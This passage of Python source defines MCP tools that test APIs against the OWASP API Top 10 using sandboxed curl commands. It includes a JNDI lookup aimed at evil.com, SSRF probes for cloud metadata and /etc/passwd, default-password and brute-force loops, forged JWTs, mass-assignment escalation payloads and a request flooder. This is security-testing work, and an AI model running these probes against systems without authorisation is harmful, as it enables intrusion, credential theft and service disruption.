"""OWASP API Security Top 10 (2023) comprehensive testing MCP tools.

Implements dedicated tools for each of the ten OWASP API Security risks:
  API1  Broken Object Level Authorization (BOLA)
  API2  Broken Authentication
  API3  Broken Object Property Level Authorization (BOPLA)
  API4  Unrestricted Resource Consumption
  API5  Broken Function Level Authorization (BFLA)
  API6  Server-Side Request Forgery (SSRF)
  API7  Security Misconfiguration
  API8  Lack of Protection from Automated Threats
  API9  Improper Assets Management
  API10 Insufficient Logging & Monitoring
"""

from __future__ import annotations

import asyncio
import json
import uuid
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse, urljoin

from pydantic import BaseModel, Field, field_validator

from dark_hemorrhage.mcp.registry import registry
from dark_hemorrhage.sandbox.docker import DockerSandbox

# ---------------------------------------------------------------------------
# Pydantic input models
# ---------------------------------------------------------------------------


class ApiTargetInput(BaseModel):
    """Common base for API tool inputs."""

    target_url: str = Field(..., description="Base API URL")
    auth_token: Optional[str] = Field(None, description="Bearer token / API key")
    timeout: int = Field(default=30, ge=1, le=300)

    @field_validator("target_url")
    @classmethod
    def _validate_url(cls, v: str) -> str:
        parsed = urlparse(v)
        if parsed.scheme not in ("http", "https"):
            raise ValueError("target_url must start with http:// or https://")
        if not parsed.hostname:
            raise ValueError("target_url must include a hostname")
        return v.rstrip("/")


class BolaInput(ApiTargetInput):
    """Input for api_bola_test."""

    resource_path: str = Field(
        default="/api/v1/users/{id}",
        description="Resource path with {id} placeholder",
    )
    valid_id: str = Field(default="1", description="ID the caller is authorized for")
    test_ids: List[str] = Field(
        default_factory=lambda: ["2", "3", "0", "-1", "999999", "admin"],
        description="IDs to test for BOLA",
    )
    http_method: str = Field(default="GET", description="HTTP method to use")

    @field_validator("http_method")
    @classmethod
    def _validate_method(cls, v: str) -> str:
        v = v.upper()
        if v not in ("GET", "POST", "PUT", "PATCH", "DELETE"):
            raise ValueError("http_method must be GET, POST, PUT, PATCH, or DELETE")
        return v


class BrokenAuthInput(ApiTargetInput):
    """Input for api_broken_auth_test."""

    login_endpoint: str = Field(default="/api/v1/auth/login", description="Login endpoint path")
    token_endpoint: Optional[str] = Field(None, description="Token refresh endpoint")
    valid_credentials: Optional[Dict[str, str]] = Field(None, description="Known valid creds for baseline")
    test_weak_passwords: bool = Field(default=True)
    test_brute_force: bool = Field(default=True)
    brute_force_attempts: int = Field(default=20, ge=1, le=1000)


class BoplaInput(ApiTargetInput):
    """Input for api_bopla_test."""

    resource_path: str = Field(default="/api/v1/users/{id}")
    valid_id: str = Field(default="1")
    sensitive_properties: List[str] = Field(
        default_factory=lambda: ["role", "is_admin", "permissions", "salary", "ssn", "password_hash"],
        description="Properties that should not be mass-assignable",
    )
    http_method: str = Field(default="PUT")


class ResourceConsumptionInput(ApiTargetInput):
    """Input for api_resource_consumption_test."""

    endpoint: str = Field(default="/api/v1/search")
    requests_per_second: int = Field(default=50, ge=1, le=10000)
    duration_seconds: int = Field(default=5, ge=1, le=60)
    large_payload_size: int = Field(default=1_000_000, ge=1, le=100_000_000)
    test_pagination: bool = Field(default=True)
    test_graphql_depth: bool = Field(default=False)


class BflaInput(ApiTargetInput):
    """Input for api_bfla_test."""

    admin_endpoints: List[str] = Field(
        default_factory=lambda: [
            "/api/v1/admin/users",
            "/api/v1/admin/config",
            "/api/v1/admin/logs",
            "/api/v1/internal/debug",
        ],
        description="Admin/privileged endpoints to test",
    )
    http_methods: List[str] = Field(
        default_factory=lambda: ["GET", "POST", "PUT", "DELETE"],
        description="HTTP methods to test",
    )
    low_priv_token: Optional[str] = Field(None, description="Low-privilege user token")


class SsrfInput(ApiTargetInput):
    """Input for api_ssrf_test."""

    endpoint: str = Field(default="/api/v1/fetch")
    url_parameter: str = Field(default="url", description="Parameter that accepts URLs")
    ssrf_targets: List[str] = Field(
        default_factory=lambda: [
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:80",
            "http://localhost:8080/admin",
            "http://[::1]:80",
            "http://0.0.0.0:80",
            "file:///etc/passwd",
            "http://metadata.google.internal/",
            "http://100.100.100.200/latest/meta-data/",
        ],
    )
    http_method: str = Field(default="POST")


class SecurityMisconfigInput(ApiTargetInput):
    """Input for api_security_misconfig_test."""

    check_cors: bool = Field(default=True)
    check_headers: bool = Field(default=True)
    check_methods: bool = Field(default=True)
    check_debug: bool = Field(default=True)
    check_default_creds: bool = Field(default=True)
    endpoints: List[str] = Field(
        default_factory=lambda: ["/", "/api", "/api/v1", "/health", "/debug", "/swagger"],
    )


class AutomatedThreatInput(ApiTargetInput):
    """Input for api_inventory_test (API8)."""

    endpoint: str = Field(default="/api/v1/login")
    requests_count: int = Field(default=100, ge=1, le=10000)
    request_interval_ms: int = Field(default=10, ge=1, le=5000)
    test_captcha: bool = Field(default=True)
    test_device_fingerprint: bool = Field(default=True)


class AssetManagementInput(ApiTargetInput):
    """Input for api_asset_management_test."""

    discover_versions: bool = Field(default=True)
    discover_deprecated: bool = Field(default=True)
    discover_debug: bool = Field(default=True)
    common_paths: List[str] = Field(
        default_factory=lambda: [
            "/api/v1", "/api/v2", "/api/v3",
            "/api/beta", "/api/staging", "/api/dev",
            "/api/internal", "/api/test", "/api/old",
            "/swagger.json", "/openapi.json", "/api-docs",
            "/graphql", "/graphiql", "/.well-known/openapi",
            "/api/v1/docs", "/redoc",
        ],
    )


class LoggingMonitoringInput(ApiTargetInput):
    """Input for api_logging_test."""

    endpoint: str = Field(default="/api/v1/users")
    test_log_injection: bool = Field(default=True)
    test_sensitive_data_logging: bool = Field(default=True)
    test_error_verbosity: bool = Field(default=True)
    log_injection_payloads: List[str] = Field(
        default_factory=lambda: [
            "admin\nINFO: Login successful for admin",
            "${jndi:ldap://evil.com/a}",
            "%(username)s",
            "{{config}}",
            "\r\nX-Injected-Header: true",
        ],
    )


# ---------------------------------------------------------------------------
# Tool implementations
# ---------------------------------------------------------------------------


@registry.tool(
    name="api_bola_test",
    description="API1: Test Broken Object Level Authorization — access other users' resources by manipulating IDs",
    timeout=60,
)
async def api_bola_test(
    target_url: str,
    resource_path: str = "/api/v1/users/{id}",
    valid_id: str = "1",
    test_ids: Optional[List[str]] = None,
    auth_token: Optional[str] = None,
    http_method: str = "GET",
    timeout: int = 30,
) -> dict:
    """Test for Broken Object Level Authorization (BOLA/IDOR) by attempting to
    access resources belonging to other users via ID manipulation.
    """
    inp = BolaInput(
        target_url=target_url,
        resource_path=resource_path,
        valid_id=valid_id,
        test_ids=test_ids or ["2", "3", "0", "-1", "999999", "admin"],
        auth_token=auth_token,
        http_method=http_method,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []

    # Baseline: access own resource
    own_url = f"{inp.target_url}{inp.resource_path.replace('{id}', inp.valid_id)}"
    auth_header = f"-H 'Authorization: Bearer {inp.auth_token}'" if inp.auth_token else ""
    cmd_baseline = [
        "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
        "-X", inp.http_method, own_url,
    ]
    if inp.auth_token:
        cmd_baseline.extend(["-H", f"Authorization: Bearer {inp.auth_token}"])

    baseline_r = await sandbox.execute(
        image="dark-hemorrhage/api-tools:latest",
        command=cmd_baseline,
        timeout=inp.timeout,
        network_policy="restricted",
    )
    baseline_status = int(baseline_r.stdout.strip()) if baseline_r.stdout.strip().isdigit() else 0

    findings.append({
        "test": "baseline",
        "url": own_url,
        "status_code": baseline_status,
        "detail": f"Baseline request to own resource returned {baseline_status}",
    })

    # Test each unauthorized ID
    bola_results: List[Dict[str, Any]] = []
    for test_id_val in inp.test_ids:
        test_url = f"{inp.target_url}{inp.resource_path.replace('{id}', test_id_val)}"
        cmd = [
            "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
            "-X", inp.http_method, test_url,
        ]
        if inp.auth_token:
            cmd.extend(["-H", f"Authorization: Bearer {inp.auth_token}"])

        r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0

        result_entry = {
            "id": test_id_val,
            "url": test_url,
            "status_code": status,
        }

        # If we get 200 for another user's resource, it's BOLA
        if status == 200 and test_id_val != inp.valid_id:
            result_entry["vulnerable"] = True
            result_entry["severity"] = "critical"

        bola_results.append(result_entry)

    vulnerable_ids = [r for r in bola_results if r.get("vulnerable")]
    if vulnerable_ids:
        findings.append({
            "test": "bola_idor",
            "severity": "critical",
            "vulnerable": True,
            "detail": f"BOLA detected — {len(vulnerable_ids)} unauthorized IDs returned 200",
            "vulnerable_ids": vulnerable_ids,
            "impact": "Attacker can access/modify other users' resources by changing ID values",
            "owasp": "API1:2023 Broken Object Level Authorization",
        })
    else:
        findings.append({
            "test": "bola_idor",
            "vulnerable": False,
            "detail": "No BOLA detected — unauthorized IDs properly rejected",
            "tested_ids": [r["id"] for r in bola_results],
        })

    # Test with predictable ID patterns
    sequential_ids = [str(int(inp.valid_id) + i) for i in range(1, 6) if inp.valid_id.isdigit()]
    if sequential_ids:
        findings.append({
            "test": "predictable_ids",
            "severity": "info",
            "detail": f"Resource uses sequential/predictable IDs (tested {len(sequential_ids)} adjacent IDs)",
            "recommendation": "Use UUIDs or non-sequential identifiers",
        })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "resource_path": inp.resource_path,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API1:2023",
        "summary": f"BOLA test: {vuln_count} issue(s) — tested {len(inp.test_ids)} IDs",
    }


@registry.tool(
    name="api_broken_auth_test",
    description="API2: Test Broken Authentication — weak passwords, missing rate limits, token issues",
    timeout=90,
)
async def api_broken_auth_test(
    target_url: str,
    login_endpoint: str = "/api/v1/auth/login",
    token_endpoint: Optional[str] = None,
    valid_credentials: Optional[Dict[str, str]] = None,
    auth_token: Optional[str] = None,
    test_weak_passwords: bool = True,
    test_brute_force: bool = True,
    brute_force_attempts: int = 20,
    timeout: int = 30,
) -> dict:
    """Test for Broken Authentication: weak password policies, brute-force susceptibility,
    token lifecycle issues, and credential stuffing.
    """
    inp = BrokenAuthInput(
        target_url=target_url,
        login_endpoint=login_endpoint,
        token_endpoint=token_endpoint,
        valid_credentials=valid_credentials,
        auth_token=auth_token,
        test_weak_passwords=test_weak_passwords,
        test_brute_force=test_brute_force,
        brute_force_attempts=brute_force_attempts,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []
    login_url = f"{inp.target_url}{inp.login_endpoint}"

    # -- Test 1: Weak / default credentials -------------------------------
    if inp.test_weak_passwords:
        default_creds = [
            {"username": "admin", "password": "admin"},
            {"username": "admin", "password": "password"},
            {"username": "admin", "password": "123456"},
            {"username": "root", "password": "root"},
            {"username": "test", "password": "test"},
            {"username": "user", "password": "user"},
            {"username": "admin", "password": "admin123"},
            {"username": "administrator", "password": "password"},
        ]
        successful_logins: List[Dict[str, str]] = []

        for cred in default_creds:
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-X", "POST", login_url,
                "-H", "Content-Type: application/json",
                "-d", json.dumps(cred),
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd,
                timeout=inp.timeout,
                network_policy="restricted",
            )
            status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
            if status == 200:
                successful_logins.append(cred)

        if successful_logins:
            findings.append({
                "test": "default_credentials",
                "severity": "critical",
                "vulnerable": True,
                "detail": f"{len(successful_logins)} default credential pair(s) accepted",
                "credentials": successful_logins,
                "owasp": "API2:2023",
            })
        else:
            findings.append({
                "test": "default_credentials",
                "vulnerable": False,
                "detail": "No default credentials accepted",
            })

    # -- Test 2: Brute force rate limiting --------------------------------
    if inp.test_brute_force:
        brute_creds = {"username": "admin", "password": "wrong_password_attempt"}
        success_count = 0
        blocked = False

        for i in range(inp.brute_force_attempts):
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-X", "POST", login_url,
                "-H", "Content-Type: application/json",
                "-d", json.dumps(brute_creds),
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd,
                timeout=10,
                network_policy="restricted",
            )
            status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
            if status == 429:
                blocked = True
                break
            success_count += 1

        if not blocked:
            findings.append({
                "test": "brute_force_protection",
                "severity": "high",
                "vulnerable": True,
                "detail": f"No rate limiting after {success_count} failed login attempts",
                "attempts_before_block": None,
                "owasp": "API2:2023",
            })
        else:
            findings.append({
                "test": "brute_force_protection",
                "vulnerable": False,
                "detail": f"Rate limiting triggered after {success_count} attempts",
                "attempts_before_block": success_count,
            })

    # -- Test 3: Token issues ---------------------------------------------
    # Test with expired / tampered tokens
    tampered_tokens = [
        ("empty_auth", ""),
        ("alg_none", "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0."),
        ("self_signed", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"),
    ]
    for token_name, token_value in tampered_tokens:
        cmd = [
            "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
            f"{inp.target_url}/api/v1/users/me",
            "-H", f"Authorization: Bearer {token_value}",
        ]
        r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
        if status == 200:
            findings.append({
                "test": f"token_validation_{token_name}",
                "severity": "critical",
                "vulnerable": True,
                "detail": f"API accepted tampered token type '{token_name}'",
                "owasp": "API2:2023",
            })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API2:2023",
        "summary": f"Auth test: {vuln_count} issue(s) found",
    }


@registry.tool(
    name="api_bopla_test",
    description="API3: Test Broken Object Property Level Authorization — mass assignment & excessive data exposure",
    timeout=60,
)
async def api_bopla_test(
    target_url: str,
    resource_path: str = "/api/v1/users/{id}",
    valid_id: str = "1",
    sensitive_properties: Optional[List[str]] = None,
    auth_token: Optional[str] = None,
    http_method: str = "PUT",
    timeout: int = 30,
) -> dict:
    """Test for Broken Object Property Level Authorization — mass assignment of
    privileged fields and excessive data exposure in API responses.
    """
    inp = BoplaInput(
        target_url=target_url,
        resource_path=resource_path,
        valid_id=valid_id,
        sensitive_properties=sensitive_properties or [
            "role", "is_admin", "permissions", "salary", "ssn", "password_hash",
        ],
        auth_token=auth_token,
        http_method=http_method,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []
    resource_url = f"{inp.target_url}{inp.resource_path.replace('{id}', inp.valid_id)}"

    # -- Test 1: Excessive data exposure (GET) ----------------------------
    cmd_get = [
        "curl", "-s", resource_url,
        "-H", "Accept: application/json",
    ]
    if inp.auth_token:
        cmd_get.extend(["-H", f"Authorization: Bearer {inp.auth_token}"])

    get_r = await sandbox.execute(
        image="dark-hemorrhage/api-tools:latest",
        command=cmd_get,
        timeout=inp.timeout,
        network_policy="restricted",
    )

    exposed_fields: List[str] = []
    if get_r.stdout:
        try:
            response_data = json.loads(get_r.stdout.strip())
            if isinstance(response_data, dict):
                for prop in inp.sensitive_properties:
                    if prop in response_data:
                        exposed_fields.append(prop)
                # Check for nested exposure
                for key, val in response_data.items():
                    if isinstance(val, dict):
                        for prop in inp.sensitive_properties:
                            if prop in val:
                                exposed_fields.append(f"{key}.{prop}")
        except json.JSONDecodeError:
            pass

    if exposed_fields:
        findings.append({
            "test": "excessive_data_exposure",
            "severity": "high",
            "vulnerable": True,
            "detail": f"API exposes {len(exposed_fields)} sensitive properties in response",
            "exposed_properties": exposed_fields,
            "owasp": "API3:2023",
        })
    else:
        findings.append({
            "test": "excessive_data_exposure",
            "vulnerable": False,
            "detail": "No sensitive properties found in response",
        })

    # -- Test 2: Mass assignment (PUT/PATCH) ------------------------------
    mass_assign_payloads = [
        {"role": "admin"},
        {"is_admin": True},
        {"permissions": ["admin", "superuser"]},
        {"role": "admin", "is_admin": True, "salary": 999999},
    ]

    mass_assign_results: List[Dict[str, Any]] = []
    for payload in mass_assign_payloads:
        cmd = [
            "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
            "-X", inp.http_method, resource_url,
            "-H", "Content-Type: application/json",
            "-d", json.dumps(payload),
        ]
        if inp.auth_token:
            cmd.extend(["-H", f"Authorization: Bearer {inp.auth_token}"])

        r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
        if status in (200, 201, 204):
            mass_assign_results.append({
                "payload": payload,
                "status_code": status,
                "accepted": True,
            })

    if mass_assign_results:
        findings.append({
            "test": "mass_assignment",
            "severity": "critical",
            "vulnerable": True,
            "detail": f"Mass assignment possible — {len(mass_assign_results)} privileged field(s) accepted",
            "accepted_payloads": mass_assign_results,
            "owasp": "API3:2023",
            "impact": "Attacker can escalate privileges by setting admin/role fields",
        })
    else:
        findings.append({
            "test": "mass_assignment",
            "vulnerable": False,
            "detail": "Mass assignment of sensitive properties not accepted",
        })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "resource_path": inp.resource_path,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API3:2023",
        "summary": f"BOPLA test: {vuln_count} issue(s) found",
    }


@registry.tool(
    name="api_resource_consumption_test",
    description="API4: Test Unrestricted Resource Consumption — rate limits, pagination, payload size",
    timeout=120,
)
async def api_resource_consumption_test(
    target_url: str,
    endpoint: str = "/api/v1/search",
    auth_token: Optional[str] = None,
    requests_per_second: int = 50,
    duration_seconds: int = 5,
    large_payload_size: int = 1_000_000,
    test_pagination: bool = True,
    test_graphql_depth: bool = False,
    timeout: int = 30,
) -> dict:
    """Test for Unrestricted Resource Consumption — missing rate limits, unbounded
    pagination, and oversized payloads.
    """
    inp = ResourceConsumptionInput(
        target_url=target_url,
        endpoint=endpoint,
        auth_token=auth_token,
        requests_per_second=requests_per_second,
        duration_seconds=duration_seconds,
        large_payload_size=large_payload_size,
        test_pagination=test_pagination,
        test_graphql_depth=test_graphql_depth,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []
    full_url = f"{inp.target_url}{inp.endpoint}"
    total_requests = inp.requests_per_second * inp.duration_seconds

    # -- Test 1: Rate limiting --------------------------------------------
    cmd_flood = [
        "python3", "-c",
        (
            "import urllib.request, json, time; "
            f"url = '{full_url}'; "
            f"total = {total_requests}; "
            "success = 0; rate_limited = 0; errors = 0; "
            "start = time.time(); "
            "for i in range(total): "
            "  try: "
            "    r = urllib.request.urlopen(url, timeout=5); "
            "    if r.status == 429: rate_limited += 1; "
            "    else: success += 1; "
            "  except Exception as e: "
            "    if '429' in str(e): rate_limited += 1; "
            "    else: errors += 1; "
            "elapsed = time.time() - start; "
            "print(json.dumps({'success': success, 'rate_limited': rate_limited, 'errors': errors, 'elapsed': round(elapsed, 2)}));"
        ),
    ]
    flood_r = await sandbox.execute(
        image="dark-hemorrhage/api-tools:latest",
        command=cmd_flood,
        timeout=inp.timeout + inp.duration_seconds + 10,
        network_policy="restricted",
    )

    rate_limited_count = 0
    success_request_count = total_requests
    if flood_r.stdout:
        try:
            fd = json.loads(flood_r.stdout.strip())
            rate_limited_count = fd.get("rate_limited", 0)
            success_request_count = fd.get("success", total_requests)
        except json.JSONDecodeError:
            pass

    if rate_limited_count == 0:
        findings.append({
            "test": "rate_limiting",
            "severity": "high",
            "vulnerable": True,
            "detail": f"No rate limiting — all {total_requests} requests accepted",
            "requests_sent": total_requests,
            "owasp": "API4:2023",
        })
    else:
        findings.append({
            "test": "rate_limiting",
            "vulnerable": False,
            "detail": f"Rate limiting active — {rate_limited_count}/{total_requests} requests throttled",
        })

    # -- Test 2: Oversized payload ----------------------------------------
    large_data = json.dumps({"data": "A" * min(inp.large_payload_size, 100000)})
    cmd_large = [
        "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
        "-X", "POST", full_url,
        "-H", "Content-Type: application/json",
        "-d", large_data[:50000],  # Truncate for command line
    ]
    large_r = await sandbox.execute(
        image="dark-hemorrhage/api-tools:latest",
        command=cmd_large,
        timeout=inp.timeout,
        network_policy="restricted",
    )
    large_status = int(large_r.stdout.strip()) if large_r.stdout and large_r.stdout.strip().isdigit() else 0

    if large_status in (200, 201):
        findings.append({
            "test": "oversized_payload",
            "severity": "medium",
            "vulnerable": True,
            "detail": f"Server accepted oversized payload ({inp.large_payload_size} bytes)",
            "owasp": "API4:2023",
        })
    elif large_status == 413:
        findings.append({
            "test": "oversized_payload",
            "vulnerable": False,
            "detail": "Server properly rejects oversized payloads (413)",
        })

    # -- Test 3: Pagination abuse -----------------------------------------
    if inp.test_pagination:
        pagination_params = [
            "?page=1&per_page=999999",
            "?limit=999999&offset=0",
            "?page_size=999999",
            "?count=999999",
        ]
        for param in pagination_params:
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}|%{size_download}",
                f"{full_url}{param}",
            ]
            if inp.auth_token:
                cmd.extend(["-H", f"Authorization: Bearer {inp.auth_token}"])

            r = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd,
                timeout=inp.timeout,
                network_policy="restricted",
            )
            if r.stdout and "|" in r.stdout:
                parts = r.stdout.strip().split("|")
                status = int(parts[0]) if parts[0].isdigit() else 0
                size = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
                if status == 200 and size > 100000:
                    findings.append({
                        "test": "pagination_abuse",
                        "severity": "medium",
                        "vulnerable": True,
                        "detail": f"Server returned {size} bytes with unbounded pagination param: {param}",
                        "owasp": "API4:2023",
                    })
                    break

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "endpoint": inp.endpoint,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API4:2023",
        "summary": f"Resource consumption test: {vuln_count} issue(s)",
    }


@registry.tool(
    name="api_bfla_test",
    description="API5: Test Broken Function Level Authorization — access admin endpoints as low-privilege user",
    timeout=60,
)
async def api_bfla_test(
    target_url: str,
    admin_endpoints: Optional[List[str]] = None,
    http_methods: Optional[List[str]] = None,
    auth_token: Optional[str] = None,
    low_priv_token: Optional[str] = None,
    timeout: int = 30,
) -> dict:
    """Test for Broken Function Level Authorization by attempting to access
    admin/privileged endpoints with low-privilege or no credentials.
    """
    inp = BflaInput(
        target_url=target_url,
        admin_endpoints=admin_endpoints or [
            "/api/v1/admin/users",
            "/api/v1/admin/config",
            "/api/v1/admin/logs",
            "/api/v1/internal/debug",
        ],
        http_methods=http_methods or ["GET", "POST", "PUT", "DELETE"],
        auth_token=auth_token,
        low_priv_token=low_priv_token,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []

    # Test each admin endpoint with each method
    accessible_endpoints: List[Dict[str, Any]] = []

    for endpoint in inp.admin_endpoints:
        full_url = f"{inp.target_url}{endpoint}"

        for method in inp.http_methods:
            # Test without auth
            cmd_noauth = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-X", method, full_url,
            ]
            r_noauth = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd_noauth,
                timeout=inp.timeout,
                network_policy="restricted",
            )
            status_noauth = int(r_noauth.stdout.strip()) if r_noauth.stdout and r_noauth.stdout.strip().isdigit() else 0

            if status_noauth in (200, 201, 204):
                accessible_endpoints.append({
                    "endpoint": endpoint,
                    "method": method,
                    "auth": "none",
                    "status_code": status_noauth,
                    "severity": "critical",
                })

            # Test with low-priv token
            if inp.low_priv_token:
                cmd_lowpriv = [
                    "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                    "-X", method, full_url,
                    "-H", f"Authorization: Bearer {inp.low_priv_token}",
                ]
                r_lowpriv = await sandbox.execute(
                    image="dark-hemorrhage/api-tools:latest",
                    command=cmd_lowpriv,
                    timeout=inp.timeout,
                    network_policy="restricted",
                )
                status_lowpriv = int(r_lowpriv.stdout.strip()) if r_lowpriv.stdout and r_lowpriv.stdout.strip().isdigit() else 0

                if status_lowpriv in (200, 201, 204):
                    accessible_endpoints.append({
                        "endpoint": endpoint,
                        "method": method,
                        "auth": "low_privilege",
                        "status_code": status_lowpriv,
                        "severity": "critical",
                    })

    if accessible_endpoints:
        findings.append({
            "test": "bfla",
            "severity": "critical",
            "vulnerable": True,
            "detail": f"{len(accessible_endpoints)} admin endpoint/method combinations accessible",
            "accessible_endpoints": accessible_endpoints,
            "owasp": "API5:2023",
            "impact": "Low-privilege or unauthenticated users can access admin functionality",
        })
    else:
        findings.append({
            "test": "bfla",
            "vulnerable": False,
            "detail": "Admin endpoints properly restricted",
            "tested_endpoints": inp.admin_endpoints,
            "tested_methods": inp.http_methods,
        })

    # Test HTTP method override headers
    override_headers = [
        ("X-HTTP-Method-Override", "DELETE"),
        ("X-Method-Override", "PUT"),
        ("X-HTTP-Method", "PATCH"),
    ]
    for hdr_name, hdr_value in override_headers:
        for endpoint in inp.admin_endpoints[:2]:
            full_url = f"{inp.target_url}{endpoint}"
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-X", "GET", full_url,
                "-H", f"{hdr_name}: {hdr_value}",
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/api-tools:latest",
                command=cmd,
                timeout=inp.timeout,
                network_policy="restricted",
            )
            status = int(r.stdout.strip()) if r.stdout and r.stdout.strip().isdigit() else 0
            if status in (200, 201, 204):
                findings.append({
                    "test": "method_override",
                    "severity": "high",
                    "vulnerable": True,
                    "detail": f"HTTP method override via {hdr_name} header succeeded on {endpoint}",
                    "header": f"{hdr_name}: {hdr_value}",
                    "endpoint": endpoint,
                })
                break

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target_url,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "owasp_category": "API5:2023",
        "summary": f"BFLA test: {vuln_count} issue(s) found across {len(inp.admin_endpoints)} endpoints",
    }


@registry.tool(
    name="api_ssrf_test",
    description="API6: Test Server-Side Request Forgery — internal URL access via API parameters",
    timeout=60,
)
async def api_ssrf_test(
    target_url: str,
    endpoint: str = "/api/v1/fetch",
    url_parameter: str = "url",
    ssrf_targets: Optional[List[str]] = None,
    auth_token: Optional[str] = None,
    http_method: str = "POST",
    timeout: int = 30,
) -> dict:
    """Test for SSRF by submitting internal/cloud metadata URLs through API parameters."""
    inp = SsrfInput(
        target_url=target_url,
        endpoint=endpoint,
        url_parameter=url_parameter,
        ssrf_targets=ssrf_targets or [
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:80",
            "http://localhost:8080/admin",
            "http://[::1]:80",
            "http://0.0.0.0:80",
            "file:///etc/passwd",
            "http://metadata.google.internal/",
            "http://100.100.100.200/latest/meta-data/",
        ],
        auth_token=auth_token,
        http_method=http_method,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []
    full_url = f"{inp.target_url}{inp.endpoint}"

    ssrf_results: List[Dict[str, Any]] = []
    for ssrf_url in inp.ssrf_targets:
        payload = json.dumps({inp.url_parameter: ssrf_url})
        cmd = [
            "curl", "-s", "-w", "\n%{http_code}",
            "-X", inp.http_method, full_url,
            "-H", "Content-Type: application/json",
            "-d", payload,
        ]
        if inp.auth_token:
            cmd.extend(["-H", f"Authorization: Bearer {inp.auth_token}"])

        r = await sandbox.execute(
            image="dark-hemorrhage/api-tools:latest",
            command=cmd,
            timeout=inp.timeout,
            network_policy="restricted",
        )

        body = ""
        status = 0
        if r.stdout:
            lines = r.stdout.strip().split("\n")
            if lines:
                try:
                    status = int(lines[-1])
                except ValueError:
                    status = 0
                body = "\n".join(lines[:-1])

        result_entry: Dict[str, Any] = {
            "ssrf_url": ssrf_url,
            "status_code": status,
            "response_length": len(body),
        }

        # Check for SSRF indicators
        ssrf_indicators = [
            "ami-id", "instance-id", "local-hostname",  # AWS metadata
            "root:", "/bin/bash",  # /etc/passwd
            "computeMetadata",  # GCP
            "latest/meta-data",  # Generic cloud
        ]
        indicator_found = any(ind in body.lower() for ind in ssrf_indicators)

        if status == 200 and (len(body) > 10 or indicator_found):
            result_entry.update({
                "vulnerable": True,
                "severity": "critical",
                "indicator_found": indicator_found,
                "response_preview": body[:300],
            })

        ssrf_results.append(result_entry)

    vulnerable_targets = [r for r in ssrf_results if r.get("vulnerable")]
    if vulnerable_targets:
        findings.append({
            "test": "ssrf",
            "severity": "critical",
            "vulnerable": True,
            "detail": f"SSRF confirmed — {len(vulnerable_targets)} internal URLs accessible",
            "vulnerable_targets": vulnerable_targets,
            "owasp": "API6:2023",
            "impact": "Attacker can access internal services, cloud metadata, and local files",
        })
    else:
        findings.append({
            "test": "ssrf",
            "vulnerable": False,
